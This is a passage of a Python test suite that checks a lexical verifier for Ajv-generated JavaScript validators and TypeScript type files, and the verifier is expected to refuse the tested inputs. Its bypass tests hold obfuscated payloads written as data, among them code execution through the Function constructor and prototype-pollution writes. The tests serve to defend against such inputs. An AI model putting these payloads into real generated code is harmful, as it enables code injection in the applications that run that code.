    def test_shadowing_through_a_later_declarator_a_pattern_an_arrow_or_a_method_shorthand_is_refused(self):
        decl = "which is neither a generated local nor a declared export"
        pattern = "does not declare a plain name"
        self.check_lines((
            ("const vErrors = null, Object = 1;", ("a declaration of Object, " + decl,)),
            ("let i0 = 0, Object = 1, Array = 2, RegExp = 3, isFinite = 4, isNaN = 5;",
             ("a declaration of i0: a loop variable", *(f"a declaration of {n}, {decl}" for n in ("Object", "Array", "RegExp", "isFinite", "isNaN")))),
            ("const err0 = 0, {Object: data0} = {};", (pattern,)),
            ("const err0 = 0, [Array] = [1];", (pattern,)),
            ("let err0, err1 = 1, , err2;", (pattern,)),
            ("const key9 = data;", ("a declaration of key9: a loop variable",)),
            ("let validate9 = data;", ("a declaration of validate9: a loop variable or a function name",)),
            ("const err0 = (Object, Array, RegExp) => 0;", ("an arrow function (=>)", "Object is not a built-in member")),
            ("const err0 = data => 0;", ("an arrow function (=>)",)),
            ("const err0 = { data0(Object) { return Object; } };", ("a method shorthand or a call right after { or ,",)),
            ("x = {a: 1, b(c) { return c; }};", ("a method shorthand or a call right after { or ,",)),
            ("x = f({a: 1}, g(2));", ("a method shorthand or a call right after { or ,",)),
        ))
        self.assert_clean((
            "const err0 = f(a, b), err1 = [1, 2], err2 = {x: 1, y: 2};",  # the names f, a, b are unknown, but the declarators are all plain locals
            "const err0 = data, err1 = data",
            "if (x) { const err0 = data } const err1 = data;",
            "for(const key0 of Object.keys(data)){ const err1 = data; }",
            "if (a) { if (b) { x = 1; } for(let i0=0; i0<len0; i0++){ y = 2; } } z = {instancePath, schemaPath: 1, params: {limit: 1}};",
        ), ("a declaration of", "does not declare a plain name", "an arrow function", "a method shorthand"))

    def test_a_computed_key_that_can_be_built_at_run_time_is_refused(self):
        bracket = "a bracket access that is not one Ajv writes"
        loopvar = "a loop variable (keyN, iN) written outside its for head"
        head = "a for loop whose head is not one Ajv writes"
        accesses = (
            "x = data[k];", 'x = data["constr"+"uctor"];', "x = data[`constructor`];", "x = data[key0];", "x = data[i0 + 1];", "x = data[0];", "x = (data)[i0];",
            "x = data.a[i0];", "x = data[i0][i0];", 'x = data[ "a" ];', "x = data1[key1];", "x = schema12.oneOf[i0];", 'x = schema12.oneOf["a"];',
            "x = schema12.properties[0];", "x = f()[0];", "x = y[0];", 'const k = "constr" + "uctor"; x = data[k][k]("return 1")();', 'data[i0 = "constructor"];',
            'const key9 = "constr" + "uctor"; x = data[key9][key9]("return 1")();',
        )
        self.check_lines([(line, (bracket,)) for line in accesses])
        # padding between the name and the bracket does not hide the name, and `?.[` is an access too
        self.check_lines([(line, (bracket,)) for line in (
            'isNaN' + ' ' * 250 + '["constr"+"uctor"];', 'isNaN' + '\n' * 250 + '["constr"+"uctor"];', 'data' + ' ' * 600 + '[k];', 'isNaN?.["constr"+"uctor"];',
            "x = data?.[i0];", "x = data1?. [ i0 ];", 'x = (isNaN)?.["constr"+"uctor"];')])
        # a branch of a oneOf below the root: schemaN, any chain of property-name segments, then .oneOf[digits]
        self.check_lines([(line, (bracket,)) for line in (
            "x = schema12.properties.rows.items.oneOf[i0];", "x = schema12.properties.rows.items.oneOf[0 + 0];", "x = schema12.properties.rows.items[0];",
            'x = schema12.properties["rows"].oneOf[0];', "x = schema12.Properties.oneOf[0];", "x = a.schema12.oneOf[0];", "x = f().schema12.oneOf[0];",
            "x = schema12.properties..oneOf[0];", "x = schema12.properties.1a.oneOf[0];", "x = schema12.properties." + "a" * 49 + ".oneOf[0];",
            "x = schema12.properties.rows.oneOf[0][0];", "x = schema12.properties.rows.anyOf[0];", "x = xschema12.oneOf[0];",
            # nested oneOf: only a branch number directly after .oneOf joins the chain, and the last bracket is always the pinned one
            'x = schema12.oneOf["x"];', "x = schema12.oneOf[k];", "x = schema12.oneOf[0+1];", "x = schema12.oneOf[ 0 ];", 'x = schema12.oneOf[0]["constructor"];', "x = schema12.oneOf[0][k];",
            "x = schema12.oneOf[0].properties.a.oneOf[k];", 'x = schema12.oneOf[0].properties.a.oneOf["x"];', "x = schema12.oneOf[0].properties.a.oneOf[0+1];",
            'x = schema12.oneOf[0].properties.a.oneOf[0]["constructor"];', "x = schema12.properties[0].oneOf[1];", "x = schema12.items[1].oneOf[0];", "x = schema12.properties.a[0].oneOf[0];",
            "x = schema12.oneOf[0][1].oneOf[0];", "x = f().oneOf[0].properties.a.oneOf[0];", "x = a.schema12.oneOf[0].properties.b.oneOf[0];", "x = schema12.oneOf[x].properties.a.oneOf[0];",
            "x = schema12.oneOf[0].Properties.a.oneOf[0];", "x = schema12.oneOf[0]..a.oneOf[0];",
            # the chain is whole: a gap before a bracket in it breaks it, and a bracket after a non-oneOf name never joins it
            "x = schema12.oneOf [0];", "x = schema12.oneOf [0].properties.a.oneOf[0];", "x = schema12.oneOf\n[0].properties.a.oneOf[0];", "x = schema12.properties.a[0].oneOf[0].b.oneOf[1];", "x = data[0]data[i0];")])
        self.assert_clean((
            "x = schema12.oneOf[0];", "x = schema12.properties.rows.items.oneOf[3];", "x = schema1.properties.a.items.items.items.oneOf[12];",
            "x = schema5.properties." + "a" * 48 + ".oneOf[0];",
            "x = schema12.properties.nested_obj.properties.pick.oneOf[1].properties.sub.oneOf[0];",
            "x = schema12.oneOf[0].oneOf[1].oneOf[2].oneOf[3];", "x = schema12.properties.a.oneOf[10].properties.b.oneOf[11].properties.c.oneOf[12];",
            "x = schema12.properties.nested_obj.properties.pick.oneOf[1].properties.sub.oneOf[1].properties.deep.oneOf[0].properties;"), (bracket,))
        self.check_lines((("x = schema12.properties.constructor.oneOf[0];", ("the text constructor",)),))
        self.check_lines((
            ('for(const key0 of ["constructor"]){ x = 1; }', (head,)),
            ('for(const key0 of Object.keys(data), ["constructor"]){ x = 1; }', (head,)),
            ("for(let i0=0; i0<len0; i0++, i0++){ x = 1; }", (head,)),
            ("for(let i0=1; i0<len0; i0++){ x = 1; }", (head,)),
            ("for(const key0 in data){ x = 1; }", (head,)),
            ('for(const key0 of Object.keys(data)){ key0 = "constructor"; }', (loopvar,)),
            ('for(let i0=0; i0<len0; i0++){ i0 = "constructor"; }', (loopvar,)),
            ('for(let i0=0; i0<len0; i0++){ i0 += "x"; }', (loopvar,)),
            ("for(let i0=0; i0<len0; i0++){ i0++; }", (loopvar,)),
            ("for(let i0=0; i0<len0; i0++){ --i0; }", (loopvar,)),
            ('key3 = "constructor";', (loopvar,)),
            ('len0 = "x";', ("an assignment to len0 of a form Ajv does not write",)),
        ))
        self.assert_clean((
            "const len0 = data1.length; for(let i0=0; i0<len0; i0++){ const err0 = data1[i0]; } x = data[i1]; y = func9.call(schema12.oneOf[0].properties,  0 ); vErrors = [err0]; z = [{instancePath}];",
        ), (bracket, loopvar, head))

    def test_the_targets_ajv_assigns_cannot_be_bound_to_a_built_in_and_a_function_name_is_only_a_function(self):
        form = "of a form Ajv does not write"
        self.check_lines((
            ("validate9 = Object.keys;", (form,)),
            ("validate9 = func0;", (form,)),
            ("validate9 += 1;", (form,)),
            ("const validate9 = data;", (form, "a declaration of validate9: a loop variable or a function name")),
            ("validate9.errors = Object;", (form,)),
            ("validate9.errors = func0;", (form,)),
            ("vErrors = Object;", (form, "Object is not a built-in member")),
            ("vErrors = func0;", (form,)),
            ("errors = Object;", (form,)),
            ("errors = func0;", (form,)),
            ("data = Object;", (form,)),
            ("data = func0;", (form,)),
            ("data9 = Object;", (form,)),
            ("data9 = func0;", (form,)),
            ("let data9 = validate1;", (form,)),
            ("len0 = data.constructor;", (form,)),
        ))
        self.assert_clean((
            "let data9 = data8[i0]; data9 = data[i1]; let data10 = data.kind; data10 = data8.items;",
            "let vErrors = null; vErrors = [err0]; vErrors = vErrors === null ? validate9.errors : vErrors.concat(validate9.errors); errors = vErrors.length; errors = 0; errors = _errs1;"
            " validate9.errors = [{instancePath, schemaPath: 1}]; validate9.errors = vErrors; let data9 = data.kind; data9 = data8.items; const len0 = data9.length;",
        ), (form,))

    def test_the_pinned_right_hand_sides_are_compared_as_the_whole_statement_not_by_prefix(self):
        form = "of a form Ajv does not write"
        prefix_cases = (
            "props9 = true || Object.assign(Array, {isArray: isNaN});",
            'props9 = validate1.evaluated.props, Object.defineProperty(Array, "isArray", {});',
            'props9 = true\nObject.defineProperty(Array, "isArray", {})',
            "let data9 = data8[i0], func0;", "let data9 = data8[i0] || func0;", "let data9 = data8[key0];", "let data9 = data8[i0].x;", "data9 = data8[0];",
            "props9 = (true);", "props9 = true, props8 = func0;", "props9 = true ? func0 : 1;", "props9 = props8 || {} || func0;", "props9 = validate1.evaluated.props.x;",
            "evaluated0.props = undefined || func0;", "evaluated0.props = props0, func0;", 'evaluated0.items = undefined, Object.defineProperty(Array, "x", {});',
            "const evaluated0 = validate1.evaluated, func0;", 'validate9.evaluated = {"props":true,"items":false}, Object.freeze(Array);',
            'validate9.evaluated = {"props":true,"dynamicProps":false,"dynamicItems":false} || func0;', "vErrors = null, Object.freeze(Array);", "vErrors = [err0].concat(func0);",
            "errors = 0 + func0;", "validate9.errors = vErrors, Object.freeze(Array);", "len0 = data1.length || func0;", "let data9 = data.kind || func0;",
        )
        self.check_lines([(line, (form,)) for line in prefix_cases])
        self.check_lines((
            ('for(const key0 of Object.keys(data), ["constructor"]){}', ("a for loop whose head is not one Ajv writes",)),
            ("x = Object.keys(data, y);", ("Object.keys( with an argument Ajv does not write",)),
            ("x = Object.keys(data).concat(func0);", ()),
            ("x = Array.isArray(data, y);", ("Array.isArray( with an argument Ajv does not write",)),
            ("x = func9.call(data, key0, y);", ("used other than as its declaration or as a call",)),
            ("x = func9.call(data, 0 , y);", ("used other than as its declaration or as a call",)),
            ("x = func63(data, y);", ("used other than as its declaration or as a call",)),
            ("x = func63(data) + func9;", ("func9 used other than",)),
            ("const func9 = Object.prototype.hasOwnProperty, func8 = Object;", ("Object is not a built-in member",)),
            ("x = Object.assign(props0, props1, Array);", ("Object.assign( with an argument Ajv does not write",)),
            ("x = Object.create(null, y);", ("Object.create( with an argument Ajv does not write",)),
            ("export const requestValidators = Object.freeze(Object.assign(Object.create(null), {\n  \"q\": validate_a_b,\n  \"r\": Array,\n}));", ("an Object.freeze that is not a whole dispatch table statement",)),
            ("export const requestValidators = Object.freeze(Object.assign(Object.create(null), {\n  \"q\": validate_a_b,\n})) || func0;", ("an Object.freeze that is not a whole dispatch table statement",)),
        ))

    def test_types_ts_is_read_as_a_structure(self):
        names = {"Tag", "Obj", "Holder", "RequestFrames"}
        found = lambda text: "\n".join(types_problems("types.ts", text, names))  # noqa: E731
        at = lambda n: f"types.ts line {n}"  # noqa: E731
        for comment in ('/// <reference path="x.d.ts" />', '/// <reference lib="dom" />', "// @ts-nocheck", "// @ts-ignore", "//@ts-ignore", "//x", "//", "// see @ts-expect-error here", "///"):
            self.assertIn(f"{at(1)}: a comment that is not a plain `// ` comment", found(f"{comment}\nexport type Tag = string;\n"), comment)
        self.assertNotIn("a comment", found("// a plain comment, with a // inside and a @ts word\nexport type Tag = string;\n"))
        cases = (
            ("  x: number;\n", f"{at(1)}: a property outside an open interface or object type"),
            ("export type Tag = string;\n  x: number;\n", f"{at(2)}: a property outside an open interface or object type"),
            ("export type Obj = {\n  x: number;\n};\n  y: number;\n", f"{at(4)}: a property outside an open interface or object type"),
            ('  | "a"\n', f"{at(1)}: a union row with no union open"),
            ('export type Tag = string;\n  | "a";\n', f"{at(2)}: a union row with no union open"),
            ('export type Tag = "a" | "b";\n  | "c";\n', f"{at(2)}: a union row with no union open"),
            ('export type Tag =\n  | "a"\n  | "b";\n  | "c";\n', f"{at(4)}: a union row with no union open"),
            ('export type Obj = {\n  v:\n    | "a"\n    | "b";\n    | "c";\n};\n', f"{at(5)}: a union row with no union open"),
            ('export type Obj =\n  | {\n    x: number;\n  }\n  | null;\n  | "z";\n', f"{at(6)}: a union row with no union open"),
            ('export type Obj = {\n  v: number;\n    | "a";\n};\n', f"{at(3)}: a union row with no union open"),
            ("export type Tag = string;\nexport type Tag = number;\n", f"{at(2)}: Tag is declared twice"),
            ("export type Obj = {\n  x: number;\n};\nexport interface Obj {\n}\n", f"{at(4)}: Obj is declared twice"),
            ("export type Obj = {\nexport type Tag = string;\n};\n", f"{at(2)}: a declaration inside an open type"),
            ("}\n", f"{at(1)}: a closing brace with nothing open"),
            ("export type Tag = string;\n};\n", f"{at(2)}: a closing brace with nothing open"),
            ("export type Obj = {\n  x: number;\n", "types.ts: a type is still open at the end"),
            ('export type Tag = Array<\n  | "a"\n  | "b">;\n  | "c";\n', f"{at(4)}: a union row with no union open"),
            ('export type Tag = Array<string>;\n  | "c";\n', f"{at(2)}: a union row with no union open"),
        )
        for text, want in cases:
            with self.subTest(text=text):
                self.assertIn(want, found(text))
        for fine in (
            "export type Tag =\n  | \"a\"\n  | \"b\";\n",
            'export type Obj = {\n  v:\n    | "a"\n    | "b";\n  w: number;\n};\n',
            "export type Obj =\n  | {\n    x: number;\n  }\n  | null;\n",
            "export type Tag = Array<{\n  y: null;\n}>;\nexport type Obj = Tag;\n",
            'export type Tag = Array<\n  | "a"\n  | "b">;\nexport type Obj = {\n  v?: Array<\n    | "a"\n    | {\n      y: null;\n    }>;\n  w: number;\n};\n',
            'export interface RequestFrames {\n  "q": Tag;\n}\n',
        ):
            self.assertEqual([p for p in types_problems("types.ts", fine, names | {"Tag"}) if "the schema gives" not in p], [], fine)

    def test_a_banned_word_is_matched_as_a_whole_token(self):
        name = "validators-events.ts"
        word = "the text {} outside a string literal"
        for line, banned in (
            ("data.prototype_id; data.prototypes; data.constructor_name; data.my_prototype; data.constructors; data.__proto__x;", ()),
            ("const data9 = data.prototype_id;", ()),
            ("data.prototype;", ("prototype",)),
            ("data.constructor;", ("constructor",)),
            ("data.prototype_id; data.prototype;", ("prototype",)),
            ("data.constructor_name; x = data.constructor ;", ("constructor",)),
            ("data.__proto__;", ("__proto__",)),
            ("data .prototype;", ("prototype",)),
            ("(data).constructor;", ("constructor",)),
        ):
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    problems = [p for p in generated_problems(self.contract) if p.startswith(f"{name}: the text ")]
                    for w in ("constructor", "prototype", "__proto__"):
                        self.assertEqual(any(word.format(w) in p for p in problems), w in banned, (line, w, problems))
                finally:
                    (self.generated / name).write_text(saved)

    def test_the_header_of_a_validators_file_is_three_comment_lines(self):
        name = "validators-events.ts"
        self.edit(name, lambda t: t.replace("// @ts-nocheck\n", "//@ts-nocheck\n", 1))
        self.assert_problem(f"{name}: the first three lines must be comments")

    def test_a_decrement_or_label_in_types_ts_is_refused(self):
        grammar = "not a declaration, a property, a union row or a closing brace"
        for line, why in (
            ("}; x: --Array", grammar),
            ("  x: --Array", grammar),
            ("  x: Array--", grammar),
            ("export type Authored = --Array;", grammar),
            ("  | --Array", grammar),
            ("  | Array--;", grammar),
            ("export type Authored = Tag-Tag;", grammar),
            ("export type Object = string;\n  x: --Object", "declares Object, which the schema does not give"),
        ):
            with self.subTest(line=line):
                saved = (self.generated / "types.ts").read_text()
                self.edit("types.ts", lambda t: t + line + "\n")
                self.assertTrue(any(why in p for p in generated_problems(self.contract)), (why, generated_problems(self.contract)))
                (self.generated / "types.ts").write_text(saved)
        # a minus sign directly before a digit is a negative number literal
        self.assertEqual(types_problems("types.ts", "export type N = -1 | -20;\n", {"N"}), [])

    def test_type_names_come_from_the_schema_and_not_from_the_manifest(self):
        expected, problems = expected_type_names(self.contract)
        self.assertEqual(problems, [])
        files, names, _ = manifest_names(self.generated)
        self.assertEqual(expected, names)
        self.assertGreater(len(expected), 370)
        # a consistent edit of types.ts and the manifest that adds a name the schema does not give
        self.edit("types.ts", lambda t: t + "export type Object = string;\n")
        doc = json.loads((self.generated / MANIFEST).read_text())
        doc["type_names"] = sorted(doc["type_names"] + ["Object"])
        (self.generated / MANIFEST).write_text(json.dumps(doc, indent=2) + "\n")
        self.assertEqual(manifest_names(self.generated)[2], [])
        self.assertEqual(types_problems("types.ts", (self.generated / "types.ts").read_text(), manifest_names(self.generated)[1]), [])  # the pinned check alone is satisfied
        self.assert_problem("manifest.json: type_names differ from the names the schema gives: extra ['Object'], missing []")
        self.assert_problem("types.ts line")  # and the declaration itself is not one the schema gives
        # a name removed from both
        self.restore("types.ts")
        doc["type_names"] = [n for n in doc["type_names"] if n not in ("Object", "Addr")]
        (self.generated / MANIFEST).write_text(json.dumps(doc, indent=2) + "\n")
        self.assert_problem("missing ['Addr']")

    def test_the_derivation_prefixes_the_file_stem_where_two_files_define_one_key(self):
        scratch = Path(self.scratch.name) / "derive"
        (scratch / "schema").mkdir(parents=True)
        index = {"files": [{"path": "a.schema.json", "id": "x"}, {"path": "b.schema.json", "id": "y"}, {"path": "unicode-policy.json", "id": None}]}
        (scratch / "schema" / "index.json").write_text(json.dumps(index))
        (scratch / "schema" / "a.schema.json").write_text(json.dumps({"$defs": {"foo_bar": {}, "x": {}, "Cap": {}}}))
        (scratch / "schema" / "b.schema.json").write_text(json.dumps({"$defs": {"foo_bar": {}, "req_one_two": {}}}))
        names, problems = expected_type_names(scratch)
        self.assertEqual(problems, [])
        self.assertEqual(names, FIXED_TYPE_NAMES | {"AFooBar", "BFooBar", "X", "Cap", "ReqOneTwo"})
        (scratch / "schema" / "b.schema.json").write_text("not json")
        self.assertIn("cannot derive the type names", expected_type_names(scratch)[1][0])
        (scratch / "schema" / "index.json").unlink()
        self.assertIn("cannot derive the type names", expected_type_names(scratch)[1][0])
        self.assertEqual((pascal("authored_label_r_n"), pascal("a__b"), pascal("Authored")), ("AuthoredLabelRN", "AB", "Authored"))

    def test_head_names_are_pinned_to_the_manifest(self):
        self.edit("types.ts", lambda t: t + "export type Extra = string;\n")
        self.assert_problem("declares Extra, which the schema does not give")
        self.restore("types.ts")
        self.edit("types.ts", lambda t: t.replace("export type Addr =", "export type Addr_ =", 1))
        self.assert_problem("the schema gives Addr, which is not declared")
        self.restore("types.ts")
        for bad in ('"type_names": ["a"]', '"type_names": ["B", "A"]', '"type_names": "x"'):
            with self.subTest(bad=bad):
                self.edit(MANIFEST, lambda t: re.sub(r'"type_names": \[.*\]', bad, t, flags=re.S))
                self.assert_problem("type_names")
                self.restore(MANIFEST)

    def test_ucs2length_must_be_beside_generated_not_in_it(self):
        (self.contract / "ucs2length.ts").unlink()
        self.assert_problem("ucs2length.ts: missing from contract/")


class VerifierBypassTest(unittest.TestCase):
    """The ways past the lexical check of generated validators that an external review found, and the sweep that followed them. Each payload is held to the whole
    verdict a hand edit has to get past (file_problems, on a minimal module) and must be refused for the stated reason; apps/dashboard/src/lib/contract/bypass.spec.ts
    holds the TypeScript check to the same payloads."""

    MEMBER = 'a "." that is not a member access'
    BRACKET = "a bracket access that is not one Ajv writes"
    ASSIGN = "which the module does not declare with let or var"
    MEMBER_ASSIGN = "an assignment to a member of"
    STEP = "an increment or decrement of a member"
    GLOBAL_CALL = "isNaN or isFinite used other than as"
    NON_ASCII = "a character outside printable ASCII"
    SIGNATURE = "a function that does not have the one signature Ajv writes"
    LABEL = "a label or case ("
    IDENT = "an identifier that is not on the list"
    SIG = 'function validate9999(data, {instancePath="", parentData, parentDataProperty, rootData=data, dynamicAnchors={}}={}){}'

    @staticmethod
    def verdict(code):
        digest = "0" * 64
        text = (f"// Generated by contract/codegen-validators.ts from contract/schema/ (DIGEST {digest}) with Ajv 8.20.0. Do not edit.\n// Regenerate.\n// @ts-nocheck\n"
                f'export const SCHEMA_DIGEST = "{digest}";\n{code}\n')
        identifiers = (CONTRACT / IDENTIFIER_LIST).read_text()
        return file_problems("validators-events.ts", text, digest, frozenset(), identifiers, frozenset())

    def refuses(self, cases):
        for code, reasons in cases:
            with self.subTest(code=code):
                problems = self.verdict(code)
                for reason in reasons:
                    self.assertTrue(any(reason in problem for problem in problems), (code, reason, problems))

    def test_what_ajv_writes_passes_so_the_refusals_are_not_an_artefact_of_the_harness(self):
        for code in (
            "let err0 = 0; err0 = 1;",
            "let err0; err0 = isNaN(data1) && isFinite(data);",
            "let err0; err0 = schema1.properties.x; err0 = schema1.oneOf[0].properties;",
            "let err0; const len0 = data1.length; for(let i0=0; i0<len0; i0++){ err0 = data1[i0]; } err0 = 0.5; err0 = data > 0 ? 1 : 2;",
            "let err0; err0 = (valid1, err1);",  # a comma expression only sequences what is allowed anyway
            "let err0; err0 = {err1: 1, get: 2};",  # a key called get is a key
            self.SIG.replace("){}", "){\n  return true;\n}"),
        ):
            with self.subTest(code=code):
                self.assertEqual(self.verdict(code), [])

    def test_s_p2_1_1_a_closing_brace_ends_an_expression_so_brace_bracket_is_a_computed_member_access(self):
        self.refuses((
            ("let err0; err0 = {}[err0];", (self.BRACKET,)),
            ('let err0; err0 = {a: 1}["a"];', (self.BRACKET,)),
            ('let err0;\nif(err0){}\n["constr"+"uctor"]("return 6 * 7")();', (self.BRACKET,)),
            ('let err0; err0 = {}["__pro" + "to__"];', (self.BRACKET,)),
            ('let err0; if(err0){ err0 = 1; } ["x"];', (self.BRACKET,)),
        ))

    def test_s_p2_1_2_a_function_keyword_is_only_the_one_signature_at_the_start_of_a_line(self):
        sig = self.SIG
        self.refuses((
            (f'const err999 = {sig}["constr" + "uctor"]("return 6 * 7")();', (self.BRACKET, self.SIGNATURE)),
            (f"const err999 = {sig};", (self.SIGNATURE,)),
            (f"let err0; err0 = ({sig});", (self.SIGNATURE,)),
            (f" {sig}", (self.SIGNATURE,)),
            (f"let err0; {sig}", (self.SIGNATURE,)),
            (f"{sig}\nlet err0; err0 = {sig};", (self.SIGNATURE,)),
            ("function validate1(data){}", (self.SIGNATURE,)),
        ))

    def test_s_p2_1_3_a_member_is_a_name_or_a_pinned_bracket_access_a_dot_and_a_name_with_no_space_around_the_dot(self):
        self.refuses((
            ('let err999;\nerr999 = {}["__pro" + "to__"];\nerr999 .polluted = true;', (self.BRACKET, self.MEMBER)),
            ("(data).pwn = 1;", (self.MEMBER,)),
            ("data .pwn2 = 2;", (self.MEMBER,)),
            ("(data).pwn++;", (self.MEMBER,)),
            ("(data).x.y = 1;", (self.MEMBER, self.MEMBER_ASSIGN)),
            ("(data).x.y++;", (self.MEMBER, self.STEP)),
            ("data. pwn = 1;", (self.MEMBER,)),
            ("data.\npwn = 1;", (self.MEMBER,)),
            ("isNaN(data).x = 1;", (self.MEMBER,)),
            ("{}.x = 1;", (self.MEMBER,)),
            ('let err0; err0 = "s".length;', (self.MEMBER,)),
            ("let err0; err0 = 1..x;", (self.MEMBER,)),
            ("let err0; err0 = 1.5.x;", (self.MEMBER,)),
            ("let err0; err0 = .5;", (self.MEMBER,)),
            ("let err0; err0 = data?.x;", (self.MEMBER,)),
            ("let err0; err0 = [...data];", (self.MEMBER,)),
            (".err1 = 1;", (self.MEMBER,)),  # a dot at the very start of the text
            ("let err0; err0 = data.", (self.MEMBER,)),  # and at the very end
            ("let err0, i0; data1[i0].polluted = 1;", (self.MEMBER_ASSIGN,)),
            ("let err0, i0; err0 = data1 [i0];", (self.BRACKET,)),
            ("let err0, i0; err0 = data1[i0] [i0];", (self.BRACKET,)),
        ))

    def test_s_p2_2_a_name_the_module_does_not_declare_is_never_assigned_and_isnan_and_isfinite_are_only_called_on_the_input(self):
        assign, call = self.ASSIGN, self.GLOBAL_CALL
        self.refuses(tuple((code, (assign,)) for code in (
            "isNaN = valid1;", "isFinite = valid1;", "isNaN ||= valid1;", "isNaN &&= valid1;", "isNaN ??= valid1;", "isNaN++;", "isNaN--;", "++isFinite;", "--isNaN;",
            "undefined = 1;", "Object = valid1;", "Array += 1;", "RegExp = 1;", "data = valid1;", "rootData = valid1;", "errors = 1;", "vErrors++;", "func63 = valid1;",
        )) + (
            ("let err0; err0 = isNaN;", (call,)),
            ("let err0; err0 = isNaN(valid1);", (call,)),
            ("let err0; err0 = isFinite(err0);", (call,)),
            ('let err0; err0 = isNaN["x"];', (call, self.BRACKET)),
            ('let err0; err0 = isNaN ["x"];', (call, self.BRACKET)),
        ))

    def test_a_name_outside_printable_ascii_is_refused_outside_a_string_literal(self):
        non_ascii = self.NON_ASCII
        self.refuses(tuple((code, (non_ascii,)) for code in (
            "let err0; err0 = \u00aa[0];", "let \u00aaerr1;", "let err0; err0 = \u00badata;", "let err0;\u00a0err0 = 1;", "let err0; err0 = 1;\u2028err0 = 2;",
            "let err0; err0 = 1;\x00", "let err0; err0 = 1;\x7f",
        )))
        self.assertEqual(self.verdict('let err0; err0 = "\u00e9 \u00aa";'), [], "inside a string literal the characters are data")

    def test_the_sweep_computed_access_on_any_receiver_accessors_with_labels_import_eval_globalthis_this_arguments_and_new_globals(self):
        bracket, ident, label = self.BRACKET, self.IDENT, self.LABEL
        self.refuses((
            ('let err0; err0 = isNaN(data)["x"];', (bracket,)),
            ('let err0; err0 = (err0)["x"];', (bracket,)),
            ('let err0; err0 = [1]["x"];', (bracket,)),
            ('let err0; err0 = "s"["x"];', (bracket,)),
            ('let err0; err0 = data?.["x"];', (bracket, self.MEMBER)),
            ('let err0; err0 = new RegExp("a", "u")["x"];', (bracket,)),
            ('let err0; err0 = Object.keys(data)["x"];', (bracket,)),
            ('let err0, i0; err0 = data1[i0]["x"];', (bracket,)),
            ('let err0; err0 = data["x"];', (bracket,)),
            ('let err0; err0 = err0 ["x"];', (bracket,)),
            ("let err0; err0 = {get err1(){return 1}};", (ident,)),
            ("let err0; err0 = {set err1(err2){}};", (ident,)),
            ("with(data){}", (ident,)),
            ("err1: if(err0){break err1;}", (label,)),
            ("let err0; err0 = 1; err1: for(;;){break err1;}", (label,)),
            ("let err0; if(err0){}err1: err0 = 2;", (label,)),
            ("err1: err0 = 2;", (label,)),
            ('let err0; err0 = import("x");', ("import(",)),
            ('let err0; err0 = eval("1");', ("eval(",)),
            ("let err0; err0 = globalThis;", (ident,)),
            ("let err0; err0 = this;", (ident,)),
            ("let err0; err0 = arguments;", (ident,)),
            ("let err0; err0 = new.target;", ("new before anything other than RegExp",)),
            ("let err0; err0 = Reflect;", (ident,)),
            ("let err0; err0 = Proxy;", (ident,)),
            ("let err0; err0 = Symbol;", (ident,)),
            ("let err0; err0 = Number;", (ident,)),
            ("let err0; err0 = JSON;", (ident,)),
            ("let err0; err0 = parseInt;", (ident,)),
            ("let err0; err0 = `x`;", ("backtick",)),
            ("let err0; err0 = String.raw`x`;", ("backtick",)),
            ("let err0; err0 = async()=>1;", ("an arrow function",)),
            ("class valid5{}", (ident,)),
            ("let err0; delete data.err2;", (ident,)),
            ("let err0; err0 = void 0;", (ident,)),
            ("let err0; err0 = 1 in data;", (ident,)),
        ))

    def test_p3_a_dot_follows_a_bracket_only_when_the_bracket_is_a_pinned_access_not_an_array_literal(self):
        self.refuses((
            ("[data].length = 0;", (self.MEMBER,)),
            ("[data].at(0);", (self.MEMBER,)),
            ("[data].x.y = 1;", (self.MEMBER,)),
            ("let err0; err0 = [data, err0].length;", (self.MEMBER,)),
            ("let err0; err0 = [][0].x;", (self.MEMBER,)),
            ("let err0; err0 = [[data]].x;", (self.MEMBER,)),
            ("let err0; err0 = (data)[0].x;", (self.MEMBER, self.BRACKET)),
            ("let err0; err0 = data1[err0].x;", (self.MEMBER, self.BRACKET)),
        ))
        for code in (
            "let err0; const len0 = data1.length; for(let i0=0; i0<len0; i0++){ err0 = data1[i0].kind; }",
            "let err0; err0 = schema1.oneOf[0].properties; err0 = schema1.properties.x.oneOf[1].properties.y;",
        ):
            with self.subTest(code=code):
                self.assertEqual(self.verdict(code), [])

    UNCLOSED = "a const, let or var with a ( [ or { still open at the end of the text"

    def test_a_const_let_or_var_with_an_opener_left_open_at_the_end_of_the_text_is_refused_and_the_scan_ends_there(self):
        self.refuses(tuple((code, (self.UNCLOSED,)) for code in (
            "const data(", "var data(", "let err0 = (", "let err0 = [1,", "let err0 = {", "const {", "let (", "let err0 = (1, [2, {3", "let err0; let err1 = (let err2 = 1,",
        )))
        for code in ("let err0 = (1), err1 = [2], err2 = {a: 3}; err0 = 1;", "let err0 = 1, err1", "let err0 = 1;\nlet err1 = 2;\n", "let "):
            with self.subTest(code=code):
                self.assertEqual([p for p in self.verdict(code) if self.UNCLOSED in p], [])

    def test_the_declaration_scan_is_one_pass_and_never_waits_for_a_closer_that_does_not_come(self):
        """Each payload runs in its own interpreter under a time bound, so that a scan that never ends (a loop that waits for a closer) fails here instead of
        hanging the suite. The scan before the fix looped forever on `const data(`."""
        n = 100_000
        payloads = ("const data(", "var data(", "let err1 = (" * (400_000 // 12), "let err1 = (" * (n // 12), "const data(" * (n // 11), "let err0 = " + "[" * n, "let err1 = {" * (n // 12), "let err1 = 1, " * (n // 14))
        for payload in payloads:
            with self.subTest(payload=payload[:24]):
                # the child times the scan alone (not the start of the interpreter), and prints whether a declaration was left open, and how long the scan took
                code = (f"import sys, time; sys.path.insert(0, sys.argv[1]); import {Path(__file__).stem} as t; text = sys.stdin.read(); started = time.perf_counter(); "
                        "declared, unclosed = t.declarators(text); print(unclosed, time.perf_counter() - started)")
                # A scan that never ends raises subprocess.TimeoutExpired here, which fails the test.
                done = subprocess.run([sys.executable, "-I", "-B", "-c", code, str(Path(__file__).resolve().parent)], input=payload, capture_output=True, text=True, timeout=20)
                self.assertEqual(done.returncode, 0, done.stderr[-300:])
                unclosed, seconds = done.stdout.split()
                self.assertLess(float(seconds), 1.5, "a scan that copies the text for each open declaration takes seconds at 400,000 characters")
                self.assertEqual(unclosed, "False" if payload.startswith("let err1 = 1,") else "True")

    PAREN = "a ( that starts a statement or follows ), ] or }"

    def test_a_const_name_is_never_assigned_compounded_or_stepped_only_a_let_or_var_name_is_a_target(self):
        assign = self.ASSIGN
        self.refuses(tuple((code, (assign,)) for code in (
